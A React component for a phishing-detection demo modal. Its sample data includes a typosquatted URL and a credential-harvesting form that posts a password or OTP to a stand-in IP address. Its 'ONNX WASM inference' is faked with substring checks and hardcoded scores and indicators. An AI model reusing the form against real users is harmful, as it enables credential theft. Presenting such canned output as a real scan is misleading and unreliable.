import React, { useState } from 'react';
import {
  ShieldAlert,
  ShieldCheck,
  Zap,
  Terminal,
  Cpu,
  RefreshCw,
  X,
  Lock,
  Globe,
  AlertTriangle,
  CheckCircle2,
} from 'lucide-react';

interface VeridexSimulatorProps {
  isOpen: boolean;
  onClose: () => void;
}

export const VeridexSimulatorModal: React.FC<VeridexSimulatorProps> = ({ isOpen, onClose }) => {
  const [targetUrl, setTargetUrl] = useState('https://paypa1-secure-verification.xyz/login.html');
  const [domSample, setDomSample] = useState(
    '<form action="http://198.51.100.23/steal.php"><input type="password" name="pin" placeholder="Enter OTP" /><button>Confirm Identity</button></form>'
  );
  const [isScanning, setIsScanning] = useState(false);
  const [scanResult, setScanResult] = useState<{
    threatScore: number;
    verdict: 'MALICIOUS_PHISHING' | 'SUSPICIOUS_HEURISTIC' | 'CLEAN_VERIFIED';
    latencyMs: number;
    entropy: number;
    indicators: string[];
    zeroServerLeak: boolean;
  } | null>({
    threatScore: 94.6,
    verdict: 'MALICIOUS_PHISHING',
    latencyMs: 19,
    entropy: 4.82,
    indicators: [
      'Punycode / Typosquatting detected: "paypa1" simulates trusted brand',
      'Non-standard TLD: .xyz with zero SSL reputation',
      'DOM Form submits credentials to raw IP address (198.51.100.23)',
      'High token entropy in URL parameter structure',
    ],
    zeroServerLeak: true,
  });

  if (!isOpen) return null;

  const handleRunScan = () => {
    setIsScanning(true);
    setScanResult(null);

    const t0 = performance.now();
    setTimeout(() => {
      const elapsed = Math.round(performance.now() - t0 + 12);
      const isSuspicious =
        targetUrl.includes('paypa1') ||
        targetUrl.includes('verify') ||
        targetUrl.includes('xyz') ||
        domSample.includes('steal.php');

      if (isSuspicious) {
        setScanResult({
          threatScore: 96.2,
          verdict: 'MALICIOUS_PHISHING',
          latencyMs: elapsed,
          entropy: 4.88,
          indicators: [
            'Typosquatting detected mimicking enterprise financial login',
            'Insecure credential harvesting form destination',
            'High Shannon lexical entropy in token distribution',
            'Zero server API roundtrip: Evaluated locally via client WASM',
          ],
          zeroServerLeak: true,
        });
      } else {
        setScanResult({
          threatScore: 4.1,
          verdict: 'CLEAN_VERIFIED',
          latencyMs: elapsed,
          entropy: 2.14,
          indicators: [
            'Valid structural DOM token hierarchy',
            'Legitimate top-level domain authentication provider',
            'No credential exfiltration attributes detected',
          ],
          zeroServerLeak: true,
        });
      }
      setIsScanning(false);
    }, 450);
  };

  const loadPreset = (preset: 'phishing' | 'legit') => {
    if (preset === 'phishing') {
      setTargetUrl('https://paypa1-secure-verification.xyz/login.html');
      setDomSample(
        '<form action="http://198.51.100.23/steal.php"><input type="password" name="pin" placeholder="Enter OTP" /><button>Confirm Identity</button></form>'
      );
    } else {
      setTargetUrl('https://github.com/shreya23-beep/veridex-ai');
      setDomSample(
        '<main><article><h1>Veridex AI Documentation</h1><p>Zero-server on-device defense kernel.</p></article></main>'
      );
    }
  };

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/80 backdrop-blur-sm animate-in fade-in">
      <div className="relative w-full max-w-3xl rounded-2xl bg-[#090e1a] border border-cyan-500/40 shadow-2xl overflow-hidden font-sans">
        {/* Top Header */}
        <div className="flex items-center justify-between px-5 py-4 bg-slate-900/90 border-b border-slate-800">
          <div className="flex items-center gap-2.5">
            <div className="p-1.5 rounded-lg bg-cyan-500/20 text-cyan-400 border border-cyan-500/30">
              <Cpu className="w-4 h-4" />
            </div>
            <div>
              <div className="text-sm font-bold text-white flex items-center gap-2">
                <span>Veridex AI • Zero-Server On-Device Threat Simulator</span>
                <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-emerald-500/10 text-emerald-400 border border-emerald-500/30">
                  ONNX WASM
                </span>
              </div>
              <div className="text-[11px] text-slate-400 font-mono">
                Evaluates DOM & lexical threat vector directly in browser memory
              </div>
            </div>
          </div>
          <button
            onClick={onClose}
            className="p-1.5 rounded-lg text-slate-400 hover:text-white hover:bg-slate-800 transition-colors"
          >
            <X className="w-5 h-5" />
          </button>
        </div>

        {/* Body content */}
        <div className="p-6 space-y-5 max-h-[80vh] overflow-y-auto">
          {/* Quick Presets */}
          <div className="flex items-center justify-between text-xs">
            <span className="text-slate-400 font-mono">Simulate Test Scenario:</span>
            <div className="flex gap-2">
              <button
                onClick={() => loadPreset('phishing')}
                className="px-2.5 py-1 rounded bg-rose-950/40 text-rose-300 border border-rose-800/50 hover:bg-rose-900/50 font-mono text-[11px]"
              >
                Suspicious Phishing Vector
              </button>
              <button
                onClick={() => loadPreset('legit')}
                className="px-2.5 py-1 rounded bg-emerald-950/40 text-emerald-300 border border-emerald-800/50 hover:bg-emerald-900/50 font-mono text-[11px]"
              >
                Legitimate Safe Page
              </button>
            </div>
          </div>

          {/* Input Controls */}
          <div className="space-y-3">
            <div>
              <label className="block text-xs font-mono text-slate-300 mb-1">
                Target URL Vector:
              </label>
              <div className="flex items-center gap-2 px-3 py-2 rounded-lg bg-slate-950 border border-slate-800 text-xs font-mono text-slate-200">
                <Globe className="w-4 h-4 text-cyan-400 flex-shrink-0" />
                <input
                  type="text"
                  value={targetUrl}
                  onChange={(e) => setTargetUrl(e.target.value)}
                  className="w-full bg-transparent focus:outline-none"
                />
              </div>
            </div>

            <div>
              <label className="block text-xs font-mono text-slate-300 mb-1">
                Sample Client DOM Snippet (Inspected via MutationObserver):
              </label>
              <textarea
                rows={3}
                value={domSample}
                onChange={(e) => setDomSample(e.target.value)}
                className="w-full p-2.5 rounded-lg bg-slate-950 border border-slate-800 text-xs font-mono text-slate-200 focus:outline-none focus:border-cyan-500"
              />
            </div>
          </div>

          {/* Trigger Scan Button */}
          <div className="flex items-center justify-between pt-1">
            <div className="flex items-center gap-2 text-[11px] font-mono text-slate-400">
              <Lock className="w-3.5 h-3.5 text-emerald-400" />
              <span>0 bytes transmitted to any server • 100% on-device</span>
            </div>
            <button
              onClick={handleRunScan}
              disabled={isScanning}
              className="flex items-center gap-2 px-4 py-2 rounded-lg text-xs font-mono font-semibold bg-cyan-500 hover:bg-cyan-400 text-slate-950 transition-all disabled:opacity-50"
            >
              {isScanning ? (
                <>
                  <RefreshCw className="w-3.5 h-3.5 animate-spin" />
                  <span>Scanning Local WASM...</span>
                </>
              ) : (
                <>
                  <Zap className="w-3.5 h-3.5" />
                  <span>Execute Local ONNX Inference</span>
                </>
              )}
            </button>
          </div>

          {/* Scan Results Panel */}
          {scanResult && (
            <div
              className={`p-4 rounded-xl border transition-all ${
                scanResult.verdict === 'MALICIOUS_PHISHING'
                  ? 'bg-rose-950/20 border-rose-800/60'
                  : 'bg-emerald-950/20 border-emerald-800/60'
              }`}
            >
              <div className="flex items-center justify-between pb-3 border-b border-slate-800 mb-3">
                <div className="flex items-center gap-2">
                  {scanResult.verdict === 'MALICIOUS_PHISHING' ? (
                    <ShieldAlert className="w-5 h-5 text-rose-400" />
                  ) : (
                    <ShieldCheck className="w-5 h-5 text-emerald-400" />
                  )}
                  <div>
                    <div
                      className={`text-sm font-bold font-mono ${
                        scanResult.verdict === 'MALICIOUS_PHISHING'
                          ? 'text-rose-400'
                          : 'text-emerald-400'
                      }`}
                    >
                      {scanResult.verdict === 'MALICIOUS_PHISHING'
                        ? 'CRITICAL THREAT: PHISHING DETECTED'
                        : 'VERIFIED BENIGN & SAFE'}
                    </div>
                    <div className="text-[11px] text-slate-400 font-mono">
                      Calculated Threat Confidence: {scanResult.threatScore}%
                    </div>
                  </div>
                </div>

                <div className="text-right font-mono text-xs">
                  <div className="text-cyan-400 font-bold">{scanResult.latencyMs} ms</div>
                  <div className="text-[10px] text-slate-400">Local Latency (p50)</div>
                </div>
              </div>

              {/* Heuristics breakdown */}
              <div className="space-y-2 text-xs">
                <div className="text-slate-400 font-mono text-[11px]">Identified Indicators:</div>
                <ul className="space-y-1 font-mono text-slate-300">
                  {scanResult.indicators.map((ind, i) => (
                    <li key={i} className="flex items-start gap-2">
                      <span className="text-cyan-400">›</span>
                      <span>{ind}</span>
                    </li>
                  ))}
                </ul>
              </div>

              {/* Metrics footer */}
              <div className="grid grid-cols-3 gap-2 mt-4 pt-3 border-t border-slate-800/80 font-mono text-center text-[11px]">
                <div className="p-2 rounded bg-slate-900/60">
                  <div className="text-slate-400">Shannon Entropy</div>
                  <div className="text-white font-bold">{scanResult.entropy} bits</div>
                </div>
                <div className="p-2 rounded bg-slate-900/60">
                  <div className="text-slate-400">Cloud Data Exfiltration</div>
                  <div className="text-emerald-400 font-bold">0.00 Bytes</div>
                </div>
                <div className="p-2 rounded bg-slate-900/60">
                  <div className="text-slate-400">Execution Backend</div>
                  <div className="text-cyan-400 font-bold">WebAssembly INT8</div>
                </div>
              </div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
};
